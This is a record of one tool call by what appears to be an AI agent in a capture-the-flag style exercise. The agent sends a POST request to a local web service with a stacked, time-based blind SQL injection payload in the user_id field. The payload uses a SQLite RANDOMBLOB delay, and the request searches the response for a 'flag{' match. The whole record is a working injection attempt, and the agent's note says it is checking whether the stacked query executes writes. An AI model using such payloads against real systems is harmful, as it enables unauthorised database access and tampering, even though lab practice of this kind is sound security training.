# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 对比响应时间确认堆叠查询是否真正执行写入","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=test\u0026user_id=10032'; SELECT CASE WHEN (SELECT COUNT(*) FROM sqlite_master) \u003e 0 THEN LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(50000000)))) ELSE 1 END--\u0026password=test","redirect-times":0,"regexp-match":"(flag\\{|error|SQL|syntax)","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32804/password/test"},"identifier":"sqli_time_blind_verify_write","next_movements":[{"id":"retry_stacked_query_syntax","op":"doing"}]}
```

